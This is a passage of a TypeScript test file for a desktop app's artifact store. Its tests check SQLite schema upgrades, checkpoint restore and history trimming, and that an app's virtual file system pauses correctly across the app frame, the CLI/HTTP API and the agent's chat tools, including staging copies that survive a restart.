    const staleSeed = await store.canvases.change(
      {
        tabId: staleTab.id,
        requestId: "stale-seed-v1",
        target: { card: staleCardId },
        base: 0,
        label: "Seed stale v1",
        ops: [
          { op: "put", id: "$ms", value: { type: "meta", api: 1, dataVersion: 1 } },
          {
            op: "put",
            id: "$ss",
            value: { type: "screen", name: "home", order: "a", html: "<h1>fresh-v1</h1>" },
          },
        ],
      },
      "person",
    );
    expect(staleSeed.ok).toBe(true);
    execDbFile(
      dbPath,
      "UPDATE app_data_state SET last_matched_code_content = ?, last_matched_code_version = 0 WHERE tab_id = ?",
      JSON.stringify({
        old: { type: "screen", name: "home", order: "a", html: "<h1>stale-A</h1>" },
      }),
      staleTab.id,
    );

    const corruptTab = await store.createAppTab({ groupId: GROUP_ID, title: "Corrupt Card App" });
    const corruptCardId = APP_CARD_ID;
    execDbFile(
      dbPath,
      "UPDATE canvas_cards SET content = 'null' WHERE tab_id = ? AND card_id = ?",
      corruptTab.id,
      corruptCardId,
    );

    // 4. Reopen ArtifactStore: startup backfill populates missing matched code on matching v1 app
    //    (including trashed tabs), refreshes stale non-NULL rows, skips corrupt cards without crashing
    //    startup, leaves mismatched v2/v1 app untouched, and is idempotent on a subsequent reopen.
    migrations.dispose();
    capabilities.dispose();
    migrations = undefined;
    capabilities = undefined;
    await store.close();

    store = await ArtifactStore.open(dir);
    const [afterBackfill] = queryDbFile<{
      last_matched_code_version: number | null;
      last_matched_code_content: string | null;
      updated_at: number;
    }>(
      dbPath,
      "SELECT last_matched_code_version, last_matched_code_content, updated_at FROM app_data_state WHERE tab_id = ?",
      appTab.id,
    );
    expect(afterBackfill?.last_matched_code_version).toBe(1);
    expect(afterBackfill?.last_matched_code_content).toContain("atomic-v1");

    const [trashedAfterBackfill] = queryDbFile<{
      last_matched_code_version: number | null;
      last_matched_code_content: string | null;
    }>(
      dbPath,
      "SELECT last_matched_code_version, last_matched_code_content FROM app_data_state WHERE tab_id = ?",
      trashedTab.id,
    );
    expect(trashedAfterBackfill?.last_matched_code_version).toBe(1);
    expect(trashedAfterBackfill?.last_matched_code_content).toContain("trashed-v1");

    const [staleAfterBackfill] = queryDbFile<{
      last_matched_code_version: number | null;
      last_matched_code_content: string | null;
    }>(
      dbPath,
      "SELECT last_matched_code_version, last_matched_code_content FROM app_data_state WHERE tab_id = ?",
      staleTab.id,
    );
    expect(staleAfterBackfill?.last_matched_code_version).toBe(1);
    expect(staleAfterBackfill?.last_matched_code_content).toContain("fresh-v1");

    const [mismatchAfterBackfill] = queryDbFile<{ last_matched_code_content: string | null }>(
      dbPath,
      "SELECT last_matched_code_content FROM app_data_state WHERE tab_id = ?",
      mismatchTab.id,
    );
    expect(mismatchAfterBackfill?.last_matched_code_content).toBeNull();

    // Idempotent on second reopen (does not rewrite updated_at).
    await new Promise((r) => setTimeout(r, 15));
    await store.close();
    store = await ArtifactStore.open(dir);
    const [afterSecondOpen] = queryDbFile<{ updated_at: number }>(
      dbPath,
      "SELECT updated_at FROM app_data_state WHERE tab_id = ?",
      appTab.id,
    );
    expect(afterSecondOpen?.updated_at).toBe(afterBackfill?.updated_at);

    // 5. No-op/same-content check: bumping v1 -> v2 preserves last_matched_code_content and updated_at.
    const bumpRes = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "bump-v2-preserve",
        target: { card: cardId },
        base: 1,
        label: "Bump to v2",
        ops: [
          { op: "set", id: metaId, fields: { dataVersion: 2 } },
          { op: "set", id: screenId, fields: { html: "<h1>v2</h1>" } },
          {
            op: "put",
            id: "$mig2p",
            value: {
              type: "migration",
              targetVersion: 2,
              js: "export async function migrate() {}",
            },
          },
        ],
      },
      "person",
    );
    expect(bumpRes.ok).toBe(true);
    const [afterBump] = queryDbFile<{
      last_matched_code_content: string | null;
      updated_at: number;
    }>(
      dbPath,
      "SELECT last_matched_code_content, updated_at FROM app_data_state WHERE tab_id = ?",
      appTab.id,
    );
    expect(afterBump?.last_matched_code_content).toContain("atomic-v1");
    expect(afterBump?.updated_at).toBe(afterBackfill?.updated_at);
  } finally {
    migrations?.dispose();
    capabilities?.dispose();
    await store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test("restoreCheckpoint and revertToMatchedCode trim canvas_history to MAX_HISTORY_ENTRIES", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-migrations-trim-"));
  const store = await ArtifactStore.open(dir);
  try {
    const appTab = await store.createAppTab({ groupId: GROUP_ID, title: "Trim History App" });
    const cardId = APP_CARD_ID;
    const dbPath = store.filename;

    const seedRes = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "trim-seed-v1",
        target: { card: cardId },
        base: 0,
        label: "Seed v1",
        ops: [
          { op: "put", id: "$m", value: { type: "meta", api: 1, dataVersion: 1 } },
          {
            op: "put",
            id: "$s",
            value: { type: "screen", name: "home", order: "a", html: "<h1>v1</h1>" },
          },
        ],
      },
      "person",
    );
    expect(seedRes.ok).toBe(true);
    const metaId = seedRes.ok ? seedRes.refs.$m! : "";
    const screenId = seedRes.ok ? seedRes.refs.$s! : "";

    const bumpRes = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "trim-bump-v2",
        target: { card: cardId },
        base: 1,
        label: "Bump v2",
        ops: [
          { op: "set", id: metaId, fields: { dataVersion: 2 } },
          { op: "set", id: screenId, fields: { html: "<h1>v2</h1>" } },
          {
            op: "put",
            id: "$mig2t",
            value: {
              type: "migration",
              targetVersion: 2,
              js: "export async function migrate() {}",
            },
          },
        ],
      },
      "person",
    );
    expect(bumpRes.ok).toBe(true);

    // Create a paired v1 checkpoint via commitVolumeWithCheckpoint (live data -> v2).
    const cloned = await store.appMigrations.cloneLiveToVolume(appTab.id, "migrate:trim-test");
    const swapped = await store.appMigrations.commitVolumeWithCheckpoint({
      tabId: appTab.id,
      sourceVolumeId: "migrate:trim-test",
      expectedDataVersion: cloned.dataVersion,
      expectedVfsSeq: cloned.vfsSeq,
      targetDataVersion: 2,
      label: "Before v2",
    });

    const fillHistoryToLimit = () => {
      const db = new DatabaseSync(dbPath);
      try {
        const [{ version }] = db
          .prepare("SELECT version FROM canvas_cards WHERE tab_id = ? AND card_id = ?")
          .all(appTab.id, cardId) as { version: number }[];
        const [{ n }] = db
          .prepare("SELECT count(*) AS n FROM canvas_history WHERE tab_id = ? AND scope = ?")
          .all(appTab.id, cardId) as { n: number }[];
        let seq = version;
        const insert = db.prepare(
          `INSERT INTO canvas_history(
            tab_id, scope, seq, request_id, request_hash, actor, kind, undoes, turn_id, label,
            ops, inverse, result, bytes, created_at
          ) VALUES (?, ?, ?, ?, ?, 'person', 'do', NULL, NULL, 'Synthetic', '[]', '[]', '{}', 4, ?)`,
        );
        const now = Date.now();
        for (let i = n; i < MAX_HISTORY_ENTRIES; i++) {
          seq += 1;
          insert.run(appTab.id, cardId, seq, `synthetic-hist-${seq}`, `hash-${seq}`, now);
        }
        db.prepare("UPDATE canvas_cards SET version = ? WHERE tab_id = ? AND card_id = ?").run(
          seq,
          appTab.id,
          cardId,
        );
      } finally {
        db.close();
      }
    };

    const historyCount = () =>
      queryDbFile<{ n: number }>(
        dbPath,
        "SELECT count(*) AS n FROM canvas_history WHERE tab_id = ? AND scope = ?",
        appTab.id,
        cardId,
      )[0]!.n;

    // 1. Fill canvas_history to MAX_HISTORY_ENTRIES, then restoreCheckpoint -> must stay bounded at MAX_HISTORY_ENTRIES!
    fillHistoryToLimit();
    expect(historyCount()).toBe(MAX_HISTORY_ENTRIES);
    const restored = await store.appMigrations.restoreCheckpoint({
      tabId: appTab.id,
      checkpointId: swapped.checkpoint.id,
    });
    expect(restored.ok).toBe(true);
    if (restored.ok) expect(restored.codeChanged).toBe(true);
    expect(historyCount()).toBe(MAX_HISTORY_ENTRIES);

    // 2. Bump code to v2 while live data is at v1, fill history to MAX_HISTORY_ENTRIES, then revertToMatchedCode -> must stay bounded!
    const currentCard = await store.canvases.card(appTab.id, cardId);
    const bumpAgain = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "trim-bump-v2-again",
        target: { card: cardId },
        base: currentCard!.version,
        label: "Bump v2 again",
        ops: [
          { op: "set", id: metaId, fields: { dataVersion: 2 } },
          { op: "set", id: screenId, fields: { html: "<h1>v2-again</h1>" } },
          {
            op: "put",
            id: "$mig2t2",
            value: {
              type: "migration",
              targetVersion: 2,
              js: "export async function migrate() {}",
            },
          },
        ],
      },
      "person",
    );
    expect(bumpAgain.ok).toBe(true);
    fillHistoryToLimit();
    expect(historyCount()).toBe(MAX_HISTORY_ENTRIES);

    const reverted = await store.appMigrations.revertToMatchedCode({
      tabId: appTab.id,
    });
    expect(reverted.ok).toBe(true);
    if (reverted.ok) expect(reverted.codeChanged).toBe(true);
    expect(historyCount()).toBe(MAX_HISTORY_ENTRIES);
  } finally {
    await store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test("Paused-app VFS truth table across app frame, built-in chat (live vs staging), and CLI/HTTP /v1/apps", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-paused-truth-table-"));
  let capabilities: AppCapabilitiesService | null = null;
  let migrations: AppMigrationService | null = null;
  let server: Awaited<ReturnType<typeof startArtifactServer>> | null = null;
  try {
    const token = "synthetic-paused-truth-table-token";
    server = await startArtifactServer({
      directory: dir,
      port: 0,
      token,
      apps: (command, signal) => capabilities!.handleAppsCommand(command, signal),
    });
    const store = server.store;
    const appTab = await store.createAppTab({ groupId: GROUP_ID, title: "Paused Truth App" });
    const cardId = APP_CARD_ID;
    const chan = "paused-truth-channel";
    const mainFrame: Record<string, unknown> = {
      frameTreeNodeId: 1,
      name: "",
      url: "scope://app/index.html",
      isDestroyed: () => false,
      frames: [] as Record<string, unknown>[],
    };
    mainFrame.frames = [
      {
        frameTreeNodeId: 2,
        name: appFrameName(appTab.id, chan),
        url: "about:srcdoc",
        isDestroyed: () => false,
        parent: mainFrame,
      },
    ];
    const fakeWindow = {
      isDestroyed: () => false,
      webContents: {
        isDestroyed: () => false,
        send: vi.fn(),
        on: vi.fn(),
        once: vi.fn(),
        removeListener: vi.fn(),
        mainFrame,
      },
    };
    const workspace = async () => ({
      version: 3 as const,
      groups: [{ id: GROUP_ID, owner: { kind: "workspace" as const, id: GROUP_ID } }],
      tabs: [appTab],
      selected: appTab.id,
    });
    const agentTurns = new AppAgentTurnTracker();

    capabilities = new AppCapabilitiesService({
      window: fakeWindow as unknown as BrowserWindow,
      artifacts: store,
      workspace,
      agentTurns,
      openExternal: async () => {},
    });
    await capabilities.registerFrame({ tabId: appTab.id, channel: chan, windowId: "main" });

    migrations = new AppMigrationService({
      window: fakeWindow as unknown as BrowserWindow,
      artifacts: store,
      workspace,
      agentTurns,
      executor: {
        run: async () => ({ ok: true }),
        close: () => {},
      },
    });

    const client = new ScopeClient(server.url, token);

    await store.appCapabilities.setGrant({ tabId: appTab.id, capability: "vfs", enabled: true });
    const seedCard = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "paused-seed-v1",
        target: { card: cardId },
        base: 0,
        label: "Seed v1",
        ops: [
          {
            op: "put",
            id: "$m",
            value: { type: "meta", api: 1, dataVersion: 1, capabilities: ["vfs"] },
          },
          {
            op: "put",
            id: "$s",
            value: { type: "screen", name: "home", order: "a", html: "<h1>v1</h1>" },
          },
        ],
      },
      "person",
    );
    expect(seedCard.ok).toBe(true);
    const metaId = seedCard.ok ? seedCard.refs.$m! : "";

    await store.appVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/seed.txt", bytes: encoder.encode("v1-live-content"), parents: true }],
      "person",
    );

    // Pause the app by bumping code dataVersion 1 -> 2 while host data stays at v1.
    const bumpRes = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "paused-bump-v2",
        target: { card: cardId },
        base: 1,
        label: "Bump to v2",
        ops: [
          { op: "set", id: metaId, fields: { dataVersion: 2 } },
          {
            op: "put",
            id: "$mig2",
            value: {
              type: "migration",
              targetVersion: 2,
              js: "export async function migrate() {}",
            },
          },
        ],
      },
      "person",
    );
    expect(bumpRes.ok).toBe(true);

    // 1. App frame (`invokeVfs`) blocks BOTH reads and writes when paused.
    for (const [method, args] of [
      ["read", { ref: "/seed.txt" }],
      ["list", { ref: "/" }],
      ["stat", { ref: "/seed.txt" }],
      ["write", { ref: "/frame-blocked.txt", bytes: encoder.encode("nope") }],
    ] as const) {
      const res = await capabilities.invoke({
        tabId: appTab.id,
        channel: chan,
        capability: "vfs",
        method,
        args,
      });
      expect(res.ok).toBe(false);
      if (!res.ok && "denied" in res) {
        expect(res.denied).toBe(true);
        expect(res.error).toContain("App VFS access is paused");
      }
    }

    // 2. CLI/HTTP (`POST /v1/apps` `vfs`) allows live reads (200) and blocks live writes (409 app-paused).
    const cliList = await client.apps({ action: "vfs", tabId: appTab.id, vfs: { op: "list" } });
    expect(cliList.type).toBe("vfs");
    if (cliList.type === "vfs") {
      const data = cliList.result as { entries: { path: string }[] };
      expect(data.entries.map((e) => e.path)).toEqual(["/seed.txt"]);
    }
    const cliStat = await client.apps({
      action: "vfs",
      tabId: appTab.id,
      vfs: { op: "stat", path: "/seed.txt" },
    });
    expect(cliStat.type).toBe("vfs");
    const cliRead = await client.apps({
      action: "vfs",
      tabId: appTab.id,
      vfs: { op: "read", path: "/seed.txt" },
    });
    expect(cliRead.type).toBe("vfs");
    if (cliRead.type === "vfs") {
      expect((cliRead.result as { text: string }).text).toContain("v1-live-content");
    }
    const cliGlob = await client.apps({
      action: "vfs",
      tabId: appTab.id,
      vfs: { op: "glob", pattern: "*.txt" },
    });
    expect(cliGlob.type).toBe("vfs");
    const cliGrep = await client.apps({
      action: "vfs",
      tabId: appTab.id,
      vfs: { op: "grep", pattern: "v1-live" },
    });
    expect(cliGrep.type).toBe("vfs");

    for (const writeCmd of [
      { op: "write" as const, path: "/cli-blocked.txt", content: "nope" },
      { op: "patch" as const, path: "/seed.txt", old_string: "v1", new_string: "v2" },
      { op: "mkdir" as const, path: "/cli-dir" },
      { op: "move" as const, from: "/seed.txt", to: "/moved.txt" },
      { op: "delete" as const, path: "/seed.txt" },
    ]) {
      await expect(
        client.apps({ action: "vfs", tabId: appTab.id, vfs: writeCmd }),
      ).rejects.toMatchObject({
        status: 409,
        code: "app-paused",
      });
    }

    // 3. Built-in Edit-mode Chat (`createAppVfsToolsProvider`) allows live reads, blocks live writes when paused,
    //    and allows both reads and writes when a staging copy is active (preserving mid-turn non-fallback guard).
    const toolsProvider = createAppVfsToolsProvider({
      artifacts: store,
      workspace,
      resolveVfsBackend: (id, turnId) => migrations!.resolveAgentVfsBackend(id, turnId),
    });

    let turnId: string | undefined = "turn-paused-live";
    const liveChatTools = await toolsProvider({
      target: { tabId: appTab.id, cardId },
      harness: "claude",
      getTurnId: () => turnId,
    });
    const byName = (tools: typeof liveChatTools, name: string) =>
      tools.find((t) => t.name === name)!;

    expect((await byName(liveChatTools, "vfs_list").call({})).ok).toBe(true);
    expect((await byName(liveChatTools, "vfs_stat").call({ path: "/seed.txt" })).ok).toBe(true);
    const chatRead = await byName(liveChatTools, "vfs_read").call({ path: "/seed.txt" });
    expect(chatRead.ok).toBe(true);
    expect(chatRead.text).toContain("v1-live-content");
    expect((await byName(liveChatTools, "vfs_glob").call({ pattern: "*.txt" })).ok).toBe(true);
    expect((await byName(liveChatTools, "vfs_grep").call({ pattern: "v1-live" })).ok).toBe(true);

    for (const [name, args] of [
      ["vfs_write", { path: "/chat-blocked.txt", content: "nope" }],
      ["vfs_patch", { path: "/seed.txt", old_string: "v1", new_string: "v2" }],
      ["vfs_mkdir", { path: "/chat-dir" }],
      ["vfs_move", { from: "/seed.txt", to: "/moved.txt" }],
      ["vfs_delete", { path: "/seed.txt" }],
    ] as const) {
      const blocked = await byName(liveChatTools, name).call({ ...args });
      expect(blocked.ok).toBe(false);
      expect(blocked.text).toContain("App VFS access is paused");
    }

    // Start staging copy -> paused chat reads AND writes target staging cleanly while live VFS stays untouched.
    const staged = await migrations.startStagingCopy(appTab.id);
    expect(staged.ok).toBe(true);
    turnId = "turn-paused-staging";
    agentTurns.set({ tabId: appTab.id, active: true, causeId: turnId });
    const stagedChatTools = await toolsProvider({
      target: { tabId: appTab.id, cardId },
      harness: "claude",
      getTurnId: () => turnId,
    });
    const stagedWrite = await byName(stagedChatTools, "vfs_write").call({
      path: "/staged-only.txt",
      content: "staged-ok",
    });
    expect(stagedWrite.ok).toBe(true);
    const stagedPatch = await byName(stagedChatTools, "vfs_patch").call({
      path: "/seed.txt",
      old_string: "v1-live-content",
      new_string: "v2-staged-content",
    });
    expect(stagedPatch.ok).toBe(true);
    const stagedRead = await byName(stagedChatTools, "vfs_read").call({ path: "/seed.txt" });
    expect(stagedRead.ok).toBe(true);
    expect(stagedRead.text).toContain("v2-staged-content");

    // Live VFS remains completely untouched!
    const liveEntries = await store.appVfs.list(appTab.id, "/");
    expect(liveEntries.map((e) => e.path)).toEqual(["/seed.txt"]);
    expect(decoder.decode((await store.appVfs.read(appTab.id, "/seed.txt")).bytes)).toBe(
      "v1-live-content",
    );
    agentTurns.set({ tabId: appTab.id, active: false });
  } finally {
    migrations?.dispose();
    capabilities?.dispose();
    if (server) await server.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test("SQLite v25 -> v26 migration preserves live VFS/revisions, migrates app_checkpoint_entries to checkpoint volumes, and drops app_checkpoint_entries", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-vfs-v25-to-v26-"));
  let store = await ArtifactStore.open(dir);
  try {
    const appTab = await store.createAppTab({ groupId: GROUP_ID, title: "V25 Upgrade App" });
    const dbPath = store.filename;
    const seedRes = await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "v25-seed-code",
        target: { card: APP_CARD_ID },
        base: 0,
        label: "Seed v1 code",
        ops: [
          {
            op: "put",
            id: "$m",
            value: { type: "meta", api: 1, dataVersion: 1, capabilities: ["vfs"] },
          },
          {
            op: "put",
            id: "$s",
            value: { type: "screen", name: "home", order: "a", html: "<h1>v1-restored</h1>" },
          },
        ],
      },
      "person",
    );
    expect(seedRes.ok).toBe(true);
    const v1Card = await store.canvases.card(appTab.id, APP_CARD_ID);
    await store.close();

    // Construct an authentic v25 database state (pre-volume app_vfs_state/entries + app_checkpoint_entries).
    const now = Date.now();
    const raw = new DatabaseSync(dbPath);
    try {
      raw.exec("PRAGMA foreign_keys = OFF");
      raw.exec("BEGIN");
      raw.exec("DROP TABLE app_vfs_entries");
      raw.exec("DROP TABLE app_vfs_volumes");
      raw.exec("DROP TABLE app_vfs_state");
      raw.exec(`
        CREATE TABLE app_vfs_state (
          tab_id TEXT PRIMARY KEY REFERENCES live_tabs(id) ON DELETE CASCADE,
          next_entry_id INTEGER NOT NULL DEFAULT 1 CHECK (next_entry_id >= 1),
          next_content_id INTEGER NOT NULL DEFAULT 1 CHECK (next_content_id >= 1),
          next_revision_id INTEGER NOT NULL DEFAULT 1 CHECK (next_revision_id >= 1),
          seq INTEGER NOT NULL DEFAULT 0 CHECK (seq >= 0)
        ) STRICT;

        CREATE TABLE app_vfs_entries (
          tab_id TEXT NOT NULL REFERENCES live_tabs(id) ON DELETE CASCADE,
          id INTEGER NOT NULL CHECK (id >= 1),
          parent INTEGER,
          name TEXT NOT NULL,
          folder INTEGER NOT NULL CHECK (folder IN (0, 1)),
          content_id INTEGER,
          size INTEGER NOT NULL DEFAULT 0 CHECK (size >= 0),
          version INTEGER NOT NULL DEFAULT 0 CHECK (version >= 0),
          modified INTEGER NOT NULL,
          deleted INTEGER,
          PRIMARY KEY (tab_id, id),
          FOREIGN KEY (tab_id, parent) REFERENCES app_vfs_entries(tab_id, id) ON DELETE CASCADE,
          FOREIGN KEY (tab_id, content_id) REFERENCES app_vfs_contents(tab_id, id) ON DELETE CASCADE
        ) STRICT;

        CREATE TABLE app_checkpoint_entries (
          checkpoint_id INTEGER NOT NULL REFERENCES app_checkpoints(id) ON DELETE CASCADE,
          tab_id TEXT NOT NULL REFERENCES live_tabs(id) ON DELETE CASCADE,
          entry_id INTEGER NOT NULL CHECK (entry_id >= 1),
          parent INTEGER,
          name TEXT NOT NULL,
          path TEXT NOT NULL,
          folder INTEGER NOT NULL CHECK (folder IN (0, 1)),
          content_id INTEGER,
          size INTEGER NOT NULL DEFAULT 0 CHECK (size >= 0),
          version INTEGER NOT NULL DEFAULT 0 CHECK (version >= 0),
          modified INTEGER NOT NULL,
          PRIMARY KEY (checkpoint_id, entry_id),
          FOREIGN KEY (tab_id, content_id) REFERENCES app_vfs_contents(tab_id, id) ON DELETE CASCADE
        ) STRICT;
      `);

      // Content 1: live file, Content 2: checkpoint-only file, Content 3: soft-deleted file.
      const c1 = encoder.encode("live-moved-payload");
      const c2 = encoder.encode("checkpoint-v1-payload");
      const c3 = encoder.encode("recently-deleted-payload");
      raw.prepare("INSERT INTO app_vfs_state VALUES (?, 10, 4, 3, 7)").run(appTab.id);
      for (const [id, bytes, sha] of [
        [1, c1, "1111111111111111111111111111111111111111111111111111111111111111"],
        [2, c2, "2222222222222222222222222222222222222222222222222222222222222222"],
        [3, c3, "3333333333333333333333333333333333333333333333333333333333333333"],
      ] as const) {
        raw
          .prepare("INSERT INTO app_vfs_contents(tab_id, id, size, sha256) VALUES (?, ?, ?, ?)")
          .run(appTab.id, id, bytes.byteLength, sha);
        raw
          .prepare("INSERT INTO app_vfs_chunks(tab_id, content_id, idx, data) VALUES (?, ?, 0, ?)")
          .run(appTab.id, id, bytes);
      }

      // Live entries including a moved child (id=2) whose parent folder has higher id=5!
      raw
        .prepare("INSERT INTO app_vfs_entries VALUES (?, 5, NULL, 'docs', 1, NULL, 0, 0, ?, NULL)")
        .run(appTab.id, now);
      raw
        .prepare("INSERT INTO app_vfs_entries VALUES (?, 2, 5, 'moved.txt', 0, 1, ?, 2, ?, NULL)")
        .run(appTab.id, c1.byteLength, now);
      // Soft-deleted file with its delete revision (id=2).
      raw
        .prepare(
          "INSERT INTO app_vfs_revisions VALUES (?, 1, 2, 'person', 'create', '/docs/moved.txt', NULL, 1, NULL, ?)",
        )
        .run(appTab.id, now);
      raw
        .prepare(
          "INSERT INTO app_vfs_revisions VALUES (?, 2, 6, 'person', 'delete', '/trash-me.txt', NULL, 3, NULL, ?)",
        )
        .run(appTab.id, now);
      raw
        .prepare(
          "INSERT INTO app_vfs_entries VALUES (?, 6, NULL, 'trash-me.txt', 0, 3, ?, 1, ?, 2)",
        )
        .run(appTab.id, c3.byteLength, now);

      // Existing v24/v25 checkpoint pointing at content 2 inside a folder.
      const cpRow = raw
        .prepare(
          `INSERT INTO app_checkpoints(tab_id, label, code_version, data_version, code_content, vfs_snapshot, created_at)
           VALUES (?, 'V25 Checkpoint', 1, 1, ?, ?, ?) RETURNING id`,
        )
        .get(
          appTab.id,
          JSON.stringify(v1Card!.content),
          JSON.stringify({ fileCount: 1, totalBytes: c2.byteLength, entries: [] }),
          now,
        ) as { id: number };
      raw
        .prepare(
          "INSERT INTO app_checkpoint_entries VALUES (?, ?, 1, NULL, 'old', '/old', 1, NULL, 0, 0, ?)",
        )
        .run(cpRow.id, appTab.id, now);
      raw
        .prepare(
          "INSERT INTO app_checkpoint_entries VALUES (?, ?, 2, 1, 'saved.txt', '/old/saved.txt', 0, 2, ?, 1, ?)",
        )
        .run(cpRow.id, appTab.id, c2.byteLength, now);

      raw.exec("PRAGMA user_version = 25");
      raw.exec("COMMIT");
      raw.exec("PRAGMA foreign_keys = ON");
      expect(raw.prepare("PRAGMA foreign_key_check").all()).toEqual([]);
    } finally {
      raw.close();
    }

    // Reopen triggers idempotent v25 -> v26 upgrade.
    store = await ArtifactStore.open(dir);
    const verify = new DatabaseSync(dbPath, { readOnly: true });
    try {
      expect(verify.prepare("PRAGMA user_version").get()?.user_version).toBe(27);
      expect(verify.prepare("PRAGMA foreign_key_check").all()).toEqual([]);
      const tables = verify
        .prepare("SELECT name FROM sqlite_master WHERE type = 'table'")
        .all()
        .map((r) => r.name);
      expect(tables).toContain("app_vfs_volumes");
      expect(tables).not.toContain("app_checkpoint_entries");
    } finally {
      verify.close();
    }

    // Live entries (including moved child with id < parent.id), seq, and soft deletes survived!
    const snap = await store.appVfs.snapshot(appTab.id);
    expect(snap.seq).toBe(7);
    expect(snap.entries.map((e) => e.path)).toEqual(["/docs", "/docs/moved.txt"]);
    expect(decoder.decode((await store.appVfs.read(appTab.id, "/docs/moved.txt")).bytes)).toBe(
      "live-moved-payload",
    );
    const deletes = await store.appVfs.recentDeletes(appTab.id);
    expect(deletes.map((d) => d.path)).toEqual(["/trash-me.txt"]);

    // Migrated checkpoint volume exists and restores cleanly!
    const checkpoints = await store.appMigrations.listCheckpoints(appTab.id);
    expect(checkpoints).toHaveLength(1);
    const cpId = checkpoints[0]!.id;
    const restored = await store.appMigrations.restoreCheckpoint({
      tabId: appTab.id,
      checkpointId: cpId,
    });
    expect(restored.ok).toBe(true);
    expect(decoder.decode((await store.appVfs.read(appTab.id, "/old/saved.txt")).bytes)).toBe(
      "checkpoint-v1-payload",
    );

    // Reopen a second time to verify v26 upgrade is strictly idempotent.
    await store.close();
    store = await ArtifactStore.open(dir);
    expect(decoder.decode((await store.appVfs.read(appTab.id, "/old/saved.txt")).bytes)).toBe(
      "checkpoint-v1-payload",
    );
  } finally {
    await store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test("Persistent SQLite staging survives restart, computes fast diff, isolates quota, and GCs on discard", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-staging-persist-"));
  let store = await ArtifactStore.open(dir);
  let migrations: AppMigrationService | null = null;
  try {
    const appTab = await store.createAppTab({ groupId: GROUP_ID, title: "Persistent Staging App" });
    await store.appCapabilities.setGrant({ tabId: appTab.id, capability: "vfs", enabled: true });
    await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "staging-persist-v1",
        target: { card: APP_CARD_ID },
        base: 0,
        label: "Seed v1",
        ops: [
          {
            op: "put",
            id: "$m",
            value: { type: "meta", api: 1, dataVersion: 1, capabilities: ["vfs"] },
          },
          {
            op: "put",
            id: "$s",
            value: { type: "screen", name: "home", order: "a", html: "<h1>v1</h1>" },
          },
        ],
      },
      "person",
    );
    const unchangedPayload = new Uint8Array(64 * 1024).fill(7);
    await store.appVfs.apply(
      appTab.id,
      [
        { op: "write", ref: "/unchanged.bin", bytes: unchangedPayload, parents: true },
        { op: "write", ref: "/notes.txt", bytes: encoder.encode("live-v1") },
        { op: "write", ref: "/obsolete.txt", bytes: encoder.encode("remove-me") },
      ],
      "person",
    );

    const makeWorkspace = () => async () => ({
      version: 3 as const,
      groups: [{ id: GROUP_ID, owner: { kind: "workspace" as const, id: GROUP_ID } }],
      tabs: [appTab],
      selected: appTab.id,
    });

    const createService = (currentStore: ArtifactStore) =>
      new AppMigrationService({
        artifacts: currentStore,
        workspace: makeWorkspace(),
        executor: { run: async () => ({ ok: true }), close: () => {} },
      });

    migrations = createService(store);
    const started = await migrations.startStagingCopy(appTab.id);
    expect(started.ok).toBe(true);

    // Edit staging via agent vfs_* tools: modify /notes.txt, add /staged-big.bin, delete /obsolete.txt.
    const stagingUniquePayload = new Uint8Array(48 * 1024).fill(9);
    const turn1 = "turn-before-restart";
    migrations.setAgentTurn({ tabId: appTab.id, active: true, causeId: turn1 });
    const tools1 = buildAppVfsAgentTools({
      artifacts: store,
      tabId: appTab.id,
      harness: "claude",
      getTurnId: () => turn1,
      resolveVfsBackend: (id, tId) => migrations!.resolveAgentVfsBackend(id, tId),
    });
    expect(
      (
        await tools1
          .find((t) => t.name === "vfs_write")!
          .call({ path: "/notes.txt", content: "staged-v2" })
      ).ok,
    ).toBe(true);
    expect(
      (await tools1.find((t) => t.name === "vfs_delete")!.call({ path: "/obsolete.txt" })).ok,
    ).toBe(true);
    migrations.setAgentTurn({ tabId: appTab.id, active: false });

    // Also write a binary blob directly to the staging volume.
    await store.appVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/staged-big.bin", bytes: stagingUniquePayload, parents: true }],
      "person",
      STAGING_VOLUME_ID,
    );

    // Non-live staging volume deletes directly without creating revision rows or soft-deletes.
    expect(await store.appVfs.recentDeletes(appTab.id, STAGING_VOLUME_ID)).toEqual([]);
    const stagingDeleteRevs = queryDbFile<{ n: number }>(
      store.filename,
      "SELECT count(*) AS n FROM app_vfs_revisions WHERE tab_id = ? AND path = '/obsolete.txt' AND action = 'delete'",
      appTab.id,
    )[0]!.n;
    expect(stagingDeleteRevs).toBe(0);

    // Simulate full desktop restart: dispose service, close SQLite, reopen fresh store + service!
    migrations.dispose();
    migrations = null;
    await store.close();
    store = await ArtifactStore.open(dir);
    migrations = createService(store);

    // getStatus() reads persisted staging cleanly without writing to DB.
    const statusAfterRestart = await migrations.getStatus(appTab.id);
    expect(statusAfterRestart.staging).not.toBeNull();
    expect(statusAfterRestart.staging?.diff.added.map((e) => e.path)).toEqual(["/staged-big.bin"]);
    expect(statusAfterRestart.staging?.diff.modified.map((e) => e.path)).toEqual(["/notes.txt"]);
    expect(statusAfterRestart.staging?.diff.deleted.map((e) => e.path)).toEqual(["/obsolete.txt"]);
    expect(statusAfterRestart.staging?.diff.unchangedCount).toBe(1);

    // stagingRead reads persisted staged files directly from SQLite.
    const readStaged = await migrations.stagingRead(appTab.id, "/notes.txt");
    expect(readStaged.ok).toBe(true);
    if (readStaged.ok) {
      expect(decoder.decode(readStaged.result.bytes)).toBe("staged-v2");
    }

    // New agent turn immediately after restart binds to the persisted staging volume!
    const turn2 = "turn-after-restart";
    migrations.setAgentTurn({ tabId: appTab.id, active: true, causeId: turn2 });
    const tools2 = buildAppVfsAgentTools({
      artifacts: store,
      tabId: appTab.id,
      harness: "claude",
      getTurnId: () => turn2,
